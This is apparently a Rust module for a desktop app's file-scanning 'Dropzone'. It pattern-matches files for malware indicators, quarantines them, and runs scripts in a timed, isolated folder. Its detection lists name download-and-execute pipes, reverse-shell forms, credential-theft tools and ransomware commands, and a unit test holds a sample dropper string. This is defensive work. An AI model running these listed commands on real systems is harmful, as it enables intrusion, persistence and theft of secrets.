use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::Read;
use std::process::{Command, Stdio};
use std::sync::{Mutex, OnceLock};
use std::thread;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use tauri::State;

use crate::state::{push_activity, AppState};
use crate::util::{display_path, new_id, now_iso, truncate_chars, write_atomic};

#[cfg(windows)]
use std::os::windows::process::CommandExt;
#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x08000000;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DropzoneFinding {
    pub severity: String, // "critical" | "high" | "medium" | "low"
    pub category: String,
    pub title: String,
    pub detail: String,
    pub evidence: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DropzoneReport {
    pub id: String,
    pub name: String,
    pub path: String,
    pub sha256: String,
    pub size: u64,
    pub kind: String,
    pub verdict: String, // "Malicious" | "Suspicious" | "Clean"
    pub risk_score: u32,
    pub findings: Vec<DropzoneFinding>,
    pub quarantined_path: String,
    pub firebase_path: String,
    pub firebase_mirror_path: String,
    pub scope_format: Option<String>,
    pub scope_risk: Option<String>,
    pub inspected_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DropzoneTestResult {
    pub id: String,
    pub interpreter: String,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub stopped: bool,
    pub duration_ms: u64,
    pub stdout: String,
    pub stderr: String,
    pub isolated_dir: String,
    pub executed_at: String,
}

fn test_pids() -> &'static Mutex<HashMap<String, u32>> {
    static PIDS: OnceLock<Mutex<HashMap<String, u32>>> = OnceLock::new();
    PIDS.get_or_init(|| Mutex::new(HashMap::new()))
}

fn stopped_tests() -> &'static Mutex<HashSet<String>> {
    static SET: OnceLock<Mutex<HashSet<String>>> = OnceLock::new();
    SET.get_or_init(|| Mutex::new(HashSet::new()))
}

pub fn dropzone_kill_pid(pid: u32) {
    #[cfg(windows)]
    {
        let mut cmd = Command::new("taskkill");
        cmd.args(["/F", "/T", "/PID", &pid.to_string()]);
        cmd.creation_flags(CREATE_NO_WINDOW);
        let _ = cmd.stdout(Stdio::null()).stderr(Stdio::null()).status();
    }
    #[cfg(not(windows))]
    {
        let _ = Command::new("kill").args(["-TERM", &pid.to_string()]).status();
    }
}

pub fn dropzone_kill_all() {
    if let Ok(mut g) = test_pids().lock() {
        for (_, pid) in g.drain() {
            dropzone_kill_pid(pid);
        }
    }
}

fn classify_kind(path: &std::path::Path) -> String {
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    match ext.as_str() {
        "js" | "mjs" | "cjs" | "jsx" | "ts" | "tsx" => "JavaScript / TypeScript script".into(),
        "py" => "Python script".into(),
        "ps1" | "psm1" => "PowerShell script".into(),
        "sh" | "bash" | "zsh" => "Shell script".into(),
        "bat" | "cmd" => "Windows batch script".into(),
        "vbs" | "vbe" | "wsf" => "VBScript / WSH script".into(),
        "html" | "htm" => "HTML web page / app".into(),
        "zip" | "rar" | "7z" | "tar" | "gz" => "Archive".into(),
        "exe" | "dll" | "msi" | "com" | "scr" | "elf" | "so" | "dylib" | "bin" => "Executable / binary".into(),
        _ => "Document / data file".into(),
    }
}

fn scan_patterns(text: &str) -> Vec<DropzoneFinding> {
    let low = text.to_ascii_lowercase();
    let mut out: Vec<DropzoneFinding> = Vec::new();
    let add = |out: &mut Vec<DropzoneFinding>, sev: &str, cat: &str, title: &str, detail: &str, evidence: Vec<String>| {
        out.push(DropzoneFinding {
            severity: sev.into(),
            category: cat.into(),
            title: title.into(),
            detail: detail.into(),
            evidence: evidence.into_iter().take(4).map(|e| truncate_chars(&e.replace(['\r', '\n'], " "), 140)).collect(),
        });
    };

    // EICAR antivirus test signature.
    if text.contains("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*") {
        add(&mut out, "critical", "Malware signature", "EICAR antivirus test string detected",
            "This is the standard safe antivirus test signature. Treat as malicious test payload only inside the isolated Dropzone.", vec!["EICAR-STANDARD-ANTIVIRUS-TEST-FILE".into()]);
    }

    let groups: &[(&str, &str, &str, &str, &[&str])] = &[
        ("critical", "Download & execute", "Remote payload download-and-execute chain", "Fetches code from the network and pipes it straight into an interpreter.", &[
            "curl | bash", "curl -s | sh", "wget -qo- | sh", "wget -o - | bash", "iwr | iex", "| iex", "| bash", "| sh", "invoke-webrequest", "downloadstring(", "downloadfile(", "start-bitstransfer",
            "certutil -urlcache", "certutil -decode", "bitsadmin /transfer",
        ]),
        ("high", "Encoded execution", "Obfuscated / encoded command execution", "Uses encoded commands or dynamic code evaluation typical of droppers.", &[
            "powershell -enc", "powershell.exe -enc", "encodedcommand", "invoke-expression", "iex(", "frombase64string(", "eval(atob(", "new function(", "vm.runinthiscontext",
        ]),
        ("high", "Persistence", "Persistence mechanism indicators", "Attempts to survive reboot via registry run keys, scheduled tasks or cron.", &[
            "currentversion\\\\run", "currentversion\\run", "schtasks /create", "reg add", "crontab", "systemctl enable", "startup folder", "launchagents",
        ]),
        ("high", "Credential access", "Credential / secret harvesting indicators", "References tools or paths associated with credential theft.", &[
            "mimikatz", "lsass.exe", "procdump", "sam\\\\", "system32\\\\config\\\\sam", ".ssh/id_rsa", "aws_secret_access_key", "keychain", "login data", "cookies.sqlite",
        ]),
        ("high", "Destructive / ransomware", "Destructive or ransomware-like behaviour", "References shadow-copy deletion or encryption/extortion patterns.", &[
            "vssadmin delete shadows", "bcdedit /set", "wbadmin delete", "cipher /w", "stratum+tcp", "xmrig", "minerd", "your files have been encrypted", "decryptor",
        ]),
        ("high", "Reverse shell", "Reverse shell / raw socket shell", "Creates outbound interactive shell channels.", &[
            "/dev/tcp/", "nc -e /bin/sh", "nc.exe -e", "bash -i >&", "socket.socket(", "mysocket.connect", "new socket(",
        ]),
        ("medium", "Process execution", "Spawns child processes / system commands", "Script can run operating-system commands or arbitrary binaries.", &[
            "child_process", "execsync(", "spawnsync(", "os.system(", "subprocess.popen(", "subprocess.run(", "os.popen(", "shell_exec(", "system(", "if (test-path",
        ]),
        ("medium", "Secret / file exfiltration", "Accesses secrets or exfiltrates data", "Reads environment secrets, keys, cookies or uploads local files.", &[
            "process.env", "document.cookie", "localstorage.getitem", "form-data", "multipart/form-data", "readfile(", "fs.readfilesync(", "get-childitem -recurse", "webclient).uploadfile",
        ]),
        ("medium", "Defence evasion", "Defence evasion / security tampering", "Attempts to disable antivirus, logging or sandbox checks.", &[
            "set-mppreference", "add-mppreference -exclusion", "disableantispyware", "netsh advfirewall set", "wevtutil cl", "isdebuggerpresent", "checkremotedebuggerpresent", "ptrace",
        ]),
        ("low", "Obfuscation", "Heavy obfuscation / embedded blob", "Contains very long encoded blobs or dynamic constructors.", &[
            "atob(", "charcodeat(", "unescape(", "gzip.decompress(", "zlib.decompress(",
        ]),
    ];

    for &(sev, cat, title, detail, needles) in groups {
        let mut hits = Vec::new();
        for &n in needles {
            if low.contains(n) {
                hits.push(n.to_string());
                if hits.len() >= 4 {
                    break;
                }
            }
        }
        if !hits.is_empty() {
            add(&mut out, sev, cat, title, detail, hits);
        }
    }

    // Detect large base64-like blob.
    let longest_b64 = text
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '='))
        .map(|s| s.len())
        .max()
        .unwrap_or(0);
    if longest_b64 >= 160 {
        add(&mut out, "medium", "Obfuscation", "Large base64-like encoded blob", "Long high-entropy encoded payload may hide executables or scripts.", vec![format!("{longest_b64} contiguous base64 characters")]);
    }

    out
}

fn score_findings(findings: &[DropzoneFinding], scope_risk: Option<&str>) -> (u32, String) {
    let mut score: u32 = 0;
    for f in findings {
        score += match f.severity.as_str() {
            "critical" => 80,
            "high" => 28,
            "medium" => 12,
            _ => 4,
        };
    }
    if let Some(sr) = scope_risk {
        if sr.starts_with("High") { score += 25; }
        else if sr.starts_with("Medium") { score += 8; }
    }
    let capped = score.min(100);
    let verdict = if capped >= 70 { "Malicious" } else if capped >= 25 { "Suspicious" } else { "Clean" };
    (capped, verdict.into())
}

#[tauri::command]
pub fn dropzone_inspect(state: State<'_, AppState>, path: String) -> Result<DropzoneReport, String> {
    let src = std::path::PathBuf::from(path.trim());
    if !src.is_file() {
        return Err("Drop a file to inspect it in the isolated Dropzone.".into());
    }
    let bytes = fs::read(&src).map_err(|e| format!("Could not read file: {e}"))?;
    let size = bytes.len() as u64;
    let mut hasher = Sha256::new();
    hasher.update(&bytes);
    let sha256 = hex::encode(hasher.finalize());
    let name = src.file_name().and_then(|n| n.to_str()).unwrap_or("artifact").to_string();
    let kind = classify_kind(&src);
    let text = String::from_utf8_lossy(&bytes[..bytes.len().min(8 * 1024 * 1024)]).to_string();
    let mut findings = scan_patterns(&text);
    let scope = crate::scope::scope_analyze_file(display_path(&src)).ok();
    let scope_format = scope.as_ref().map(|s| s.format.clone());
    let scope_risk = scope.as_ref().map(|s| format!("{} ({}/100)", s.risk_level, s.risk_score));

    // Reuse Scope findings on executable / binary / archive content.
    if let Some(sc) = &scope {
        if sc.format.contains("PE") || sc.format.contains("ELF") || sc.format.contains("Mach") || sc.format.contains("executable") || kind.contains("Executable") {
            let mut sev_hits = Vec::new();
            for f in &sc.findings {
                if f.severity == "high" || f.severity == "medium" {
                    sev_hits.push(format!("{}: {}", f.category, f.title));
                }
            }
            if !sev_hits.is_empty() {
                findings.push(DropzoneFinding {
                    severity: if sc.risk_score >= 50 { "high".into() } else { "medium".into() },
                    category: "Binary analysis".into(),
                    title: format!("Scope forensic engine flagged {}", sc.format),
                    detail: format!("Entropy {:.2}/8.0 · {} section(s) · {} mitigation(s)", sc.entropy, sc.sections.len(), sc.mitigations.len()),
                    evidence: sev_hits.into_iter().take(4).collect(),
                });
            }
            if let Some(f) = sc.findings.iter().find(|f| f.category.contains("packing")) {
                findings.push(DropzoneFinding {
                    severity: "medium".into(),
                    category: "Packing".into(),
                    title: f.title.clone(),
                    detail: f.detail.clone(),
                    evidence: f.matches.clone().into_iter().take(4).collect(),
                });
            }
        }
    }

    // In-script URL list as evidence (not scored alone).
    let url_count = text.matches("http://").count() + text.matches("https://").count();
    if url_count > 0 && !findings.iter().any(|f| f.category == "Network") {
        // Informational only when code isn't otherwise suspicious.
    }

    let (risk_score, verdict) = score_findings(&findings, scope_risk.as_deref());
    let id = new_id();
    let aa = &sha256[0..2];
    let bb = &sha256[2..4];
    let dz_root = state.dir.join("dropzone");
    let quarantine_dir = dz_root.join("quarantine").join(aa).join(bb).join(&sha256);
    let _ = fs::create_dir_all(&quarantine_dir);
    let quarantined_file = quarantine_dir.join(format!("{name}.quarantined"));
    let _ = fs::write(&quarantined_file, &bytes);
    let firebase_path = format!("dropzone/quarantine/{aa}/{bb}/{sha256}");
    let mirror_dir = dz_root.join("firebase").join("deep").join(aa).join(bb);
    let _ = fs::create_dir_all(&mirror_dir);
    let mirror_file = mirror_dir.join(format!("{sha256}.json"));

    let report = DropzoneReport {
        id,
        name,
        path: display_path(&src),
        sha256,
        size,
        kind,
        verdict,
        risk_score,
        findings,
        quarantined_path: display_path(&quarantine_dir),
        firebase_path,
        firebase_mirror_path: display_path(&mirror_file),
        scope_format,
        scope_risk,
        inspected_at: now_iso(),
    };
    let _ = write_atomic(&quarantine_dir.join("report.json"), &serde_json::to_vec_pretty(&report).unwrap_or_default());
    let _ = write_atomic(&mirror_file, &serde_json::to_vec_pretty(&report).unwrap_or_default());
    let _ = state.vault_write(|v, _| {
        push_activity(
            v,
            "security",
            &format!("Dropzone inspected {} — {}", report.name, report.verdict),
            &format!("Risk {}/100 · {} finding(s) · isolated {}", report.risk_score, report.findings.len(), report.firebase_path),
            None,
            None,
        );
        Ok(())
    });
    Ok(report)
}

fn interpreter_for(ext: &str, script: &std::path::Path) -> Result<(String, Vec<String>), String> {
    match ext {
        "js" | "mjs" | "cjs" => Ok(("node".into(), vec![script.to_string_lossy().to_string()])),
        "py" => Ok(("python".into(), vec![script.to_string_lossy().to_string()])),
        "ps1" | "psm1" => Ok(("powershell.exe".into(), vec!["-NoProfile".into(), "-NonInteractive".into(), "-ExecutionPolicy".into(), "Bypass".into(), "-File".into(), script.to_string_lossy().to_string()])),
        "bat" | "cmd" => Ok(("cmd.exe".into(), vec!["/C".into(), script.to_string_lossy().to_string()])),
        "sh" | "bash" => Ok(("bash".into(), vec![script.to_string_lossy().to_string()])),
        "html" | "htm" => Err("HTML files should be previewed using the sandboxed Preview button, not executed as scripts.".into()),
        _ => Err(format!("Unsupported script type '.{ext}'. Supported: .js, .mjs, .py, .ps1, .bat, .cmd, .sh")),
    }
}

fn scrub_env(cmd: &mut Command) {
    let safe_keys = ["PATH", "SYSTEMROOT", "WINDIR", "TEMP", "TMP", "COMSPEC", "PATHEXT", "HOME", "USERPROFILE", "LANG", "LC_ALL", "TERM"];
    let existing: Vec<(String, String)> = std::env::vars().filter(|(k, _)| safe_keys.iter().any(|s| s.eq_ignore_ascii_case(k))).collect();
    cmd.env_clear();
    for (k, v) in existing {
        cmd.env(k, v);
    }
    cmd.env("IONITY_DROPZONE", "1");
    cmd.env("IONITY_ISOLATED", "1");
}

#[tauri::command]
pub fn dropzone_test_script(state: State<'_, AppState>, path: String, timeout_secs: Option<u64>, run_id: Option<String>) -> Result<DropzoneTestResult, String> {
    let src = std::path::PathBuf::from(path.trim());
    if !src.is_file() {
        return Err("Select a script file to test.".into());
    }
    let ext = src.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    let id = run_id.filter(|s| !s.trim().is_empty()).unwrap_or_else(new_id);
    let iso_dir = state.dir.join("dropzone").join("isolated").join(&id);
    fs::create_dir_all(&iso_dir).map_err(|e| format!("Could not create isolated dropzone folder: {e}"))?;
    let fname = src.file_name().and_then(|n| n.to_str()).unwrap_or("script.txt");
    let iso_script = iso_dir.join(fname);
    fs::copy(&src, &iso_script).map_err(|e| format!("Could not copy script into isolation: {e}"))?;
    let (interp, args) = interpreter_for(&ext, &iso_script)?;
    let timeout = Duration::from_secs(timeout_secs.unwrap_or(8).clamp(1, 30));

    // On Windows, try py -3 fallback when python launcher is not named python.
    let spawn_result = {
        let mut cmd = Command::new(&interp);
        cmd.args(&args)
            .current_dir(&iso_dir)
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        scrub_env(&mut cmd);
        #[cfg(windows)]
        cmd.creation_flags(CREATE_NO_WINDOW);
        cmd.spawn()
    };
    let (mut child, used_interp) = match spawn_result {
        Ok(c) => (c, interp),
        Err(_) if ext == "py" => {
            let mut cmd = Command::new("py");
            cmd.args(["-3", &iso_script.to_string_lossy()])
                .current_dir(&iso_dir)
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped());
            scrub_env(&mut cmd);
            #[cfg(windows)]
            cmd.creation_flags(CREATE_NO_WINDOW);
            (cmd.spawn().map_err(|e| format!("Python runtime not found: {e}"))?, "py -3".into())
        }
        Err(e) => return Err(format!("Could not start {interp}: {e}")),
    };

    let pid = child.id();
    if let Ok(mut g) = test_pids().lock() {
        g.insert(id.clone(), pid);
    }
    let mut out_pipe = child.stdout.take();
    let mut err_pipe = child.stderr.take();
    let out_handle = thread::spawn(move || {
        let mut s = String::new();
        if let Some(mut p) = out_pipe.take() {
            let _ = p.read_to_string(&mut s);
        }
        s
    });
    let err_handle = thread::spawn(move || {
        let mut s = String::new();
        if let Some(mut p) = err_pipe.take() {
            let _ = p.read_to_string(&mut s);
        }
        s
    });

    let started = Instant::now();
    let mut timed_out = false;
    let mut exit_code: Option<i32> = None;
    loop {
        if let Ok(st) = child.try_wait() {
            if let Some(status) = st {
                exit_code = status.code();
                break;
            }
        }
        let is_stopped = stopped_tests().lock().map(|s| s.contains(&id)).unwrap_or(false);
        if is_stopped {
            dropzone_kill_pid(pid);
            break;
        }
        if started.elapsed() > timeout {
            timed_out = true;
            dropzone_kill_pid(pid);
            break;
        }
        thread::sleep(Duration::from_millis(25));
    }
    let _ = child.kill();
    let _ = child.wait();
    let stopped = stopped_tests().lock().map(|mut s| s.remove(&id)).unwrap_or(false);
    if let Ok(mut g) = test_pids().lock() {
        g.remove(&id);
    }
    let stdout = out_handle.join().unwrap_or_default();
    let stderr = err_handle.join().unwrap_or_default();

    // Clean isolated working folder so untrusted scripts leave no residue.
    let _ = fs::remove_dir_all(&iso_dir);

    Ok(DropzoneTestResult {
        id,
        interpreter: used_interp,
        exit_code,
        timed_out,
        stopped,
        duration_ms: started.elapsed().as_millis() as u64,
        stdout: truncate_chars(stdout.trim(), 4000),
        stderr: truncate_chars(stderr.trim(), 4000),
        isolated_dir: display_path(&iso_dir),
        executed_at: now_iso(),
    })
}

#[tauri::command]
pub fn dropzone_stop_test(id: String) -> Result<bool, String> {
    let mut killed = false;
    if let Ok(mut s) = stopped_tests().lock() {
        s.insert(id.clone());
    }
    if let Ok(mut g) = test_pids().lock() {
        if let Some(pid) = g.remove(&id) {
            dropzone_kill_pid(pid);
            killed = true;
        }
    }
    Ok(killed)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dropzone_flags_eicar_and_dropper_patterns() {
        let eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let findings = scan_patterns(eicar);
        let (score, verdict) = score_findings(&findings, None);
        assert_eq!(verdict, "Malicious");
        assert!(score >= 80);

        let dropper = "powershell -enc SQBFAFgA | iex ; curl http://x | bash ; reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";
        let f2 = scan_patterns(dropper);
        let (score2, verdict2) = score_findings(&f2, None);
        assert!(score2 >= 70);
        assert_eq!(verdict2, "Malicious");

        let clean = "console.log('hello world'); const sum = (a,b) => a+b;";
        let f3 = scan_patterns(clean);
        let (score3, verdict3) = score_findings(&f3, None);
        assert_eq!(verdict3, "Clean");
        assert_eq!(score3, 0);
    }
}
